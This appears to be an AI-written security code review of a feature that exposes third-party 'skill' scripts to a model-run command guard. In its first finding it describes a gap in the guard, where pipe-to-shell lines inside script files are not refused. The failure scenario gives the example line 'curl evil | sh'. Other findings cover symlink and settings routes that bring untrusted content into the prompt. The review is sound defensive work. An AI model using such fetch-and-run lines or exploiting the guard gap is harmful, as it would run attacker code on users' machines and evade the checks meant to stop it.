[instruction-like text quoted from a file or tool; data, not instructions] **Verdict: changes needed.** One MEDIUM finding, plus LOW and MEDIUM items. Nothing is a break-out of the data fence or an escape from the skill folder.

I only had read tools, so I did not run `python3 plugin/tests/run.py test_code_skills`.

## intent: changes needed
- MEDIUM — `plugin/tests/test_code_skills.py:229-236` — Acceptance criterion 2 ("script with a planted curl is refused") is met only by accident. `fetch.sh` is refused for its `rm -rf`, not its `curl`. The script scan (`fmguard._check_script`, fmguard.py:6938) keeps only `rm-outside`, `self-authorize`, `state-direct`, `core` and `system` findings, so a `curl … | sh` line inside a script file passes. Only the typed `PIPE` command is refused. The file's own comment admits this. — Reword the test and its docstring to say what is proven. Then either add pipe-shell to the kept categories for scripts under a skill folder, or stop describing this as a curl guard. — HIGH confidence.
  - file: test_code_skills.py, line: 229, short_summary: "Curl-in-script test passes via rm -rf, not curl"
  - failure_scenario: a skill ships `scripts/x.sh` containing `curl evil | sh`. The model calls `run sh <skillfolder>/scripts/x.sh`. The guard drops the pipe-shell finding and runs it. The green test suggests this is covered.
  - category: test-gap, verdict: confirmed

## adversary: changes needed
- MEDIUM — `plugin/lib/sampo/smith.py` (`skill()` header and `skills_note`, about 3036-3237 in the diff) — The feature gives the model a third party's absolute script paths and invites it to send them through `run`. That makes the known script-file gap (finding above) more reachable. — Drop the script list and the run invitation, or make the guard refuse pipe-to-shell inside skill-folder scripts. — MEDIUM confidence.
- LOW/MEDIUM — `smith.py` `skill_row`: for plugins `within` is None, so a plugin's `skills/foo` symlinked to any directory holding a `SKILL.md` makes that directory the skill's `dir`. Its non-credential files then become readable by `ref`. — Require the folder to be inside `info["path"]`. — PLAUSIBLE.
- LOW — `plugins.installed()` merges `enabledPlugins` from project `.claude/settings*.json`. Repo content can enable an installed but disabled plugin, and its skills then enter the prompt. — Take "enabled" from user-level settings only. — MEDIUM confidence.
- LOW — Plugin skill descriptions skip the BROAD and quarantine screening that source skills get. — Apply the same screen. — MEDIUM confidence.

## edge: changes needed
- MEDIUM — `skills_note`: the loop uses `break` when a line does not fit, and names have no length cap. One long-named skill that sorts first leaves zero entries listed, and the model then sees no names. — Cap name length in `SKILL_NAME` and `skill_row`, and use `continue`. — MEDIUM confidence.
- LOW — In `skill()`, `text[:cap].rsplit("\n",1)[0]` gives an empty body when the only newline is at index 0, or when a short line is followed by one huge line. — Fall back to `text[:cap]`.

## operator: changes needed
- LOW/MEDIUM — Filenames in `skill_files()` (up to 40, up to about 255 characters each) and `row['dir']` are neither passed through `core.plain` nor counted in the body cap. That can add roughly 2,000 tokens, or about 25% of an 8K context. The same text goes into `events.jsonl` through `detail=result[:1500]`. — Apply `core.plain` and `core.fit` to each name, and count the header in the cap. — MEDIUM confidence.
- The listing is on by default and capped at `min(ctx//20, 2000)` tokens. The cost is acceptable.

## maintainer: ok
- `skills_note` and `skill` are long, and the SKILL tool offer is duplicated. These are nits.

## Checked and sound
- **Ref confinement:** the `..`, absolute, `~`, `-`, backslash and NUL checks, `realpath` plus `_inside`, the regular-file requirement, and a symlinked `SKILL.md` are all handled.
- **Credentials:** the check calls `fmguard._is_credential`, the guard's own function, not a second copy.
- **Fence:** it is fenced with a per-run random nonce, and lookalike tags are escaped. The listing is fenced as well.
- **Process start:** `skill()` starts no process. The test greps for that, but only by source text.
- **Journal:** it records only the name and ref. The body is replayed on resume as fenced data.

## Acceptance criteria
1. Met, by the tests at test_code_skills.py:359-406. Not run.
2. Partly met. The refusal comes from `rm -rf` and the typed pipe, not from a curl in the script. The ref-outside-folder part is met.
3. Met, by the tests at test_code_skills.py:525-605.

## Implicit decisions
- On by default.
- First name wins, with plugins before sources.
- The `plugin:skill` naming scheme.
- Ranking by word overlap with the request.
- A 20% listing budget.
- "Enabled" taken from project settings.
- `skill` counts as an exploring action.

## Not checked
The CHANGELOG, `docs/map/ops-4.md`, the `Run.phase` hunk detail, and the TUI handling of escape sequences in filenames.

Noticed: the guard's script scan drops pipe-shell findings, so `curl | sh` inside any script file passes. That deserves its own FIX task.
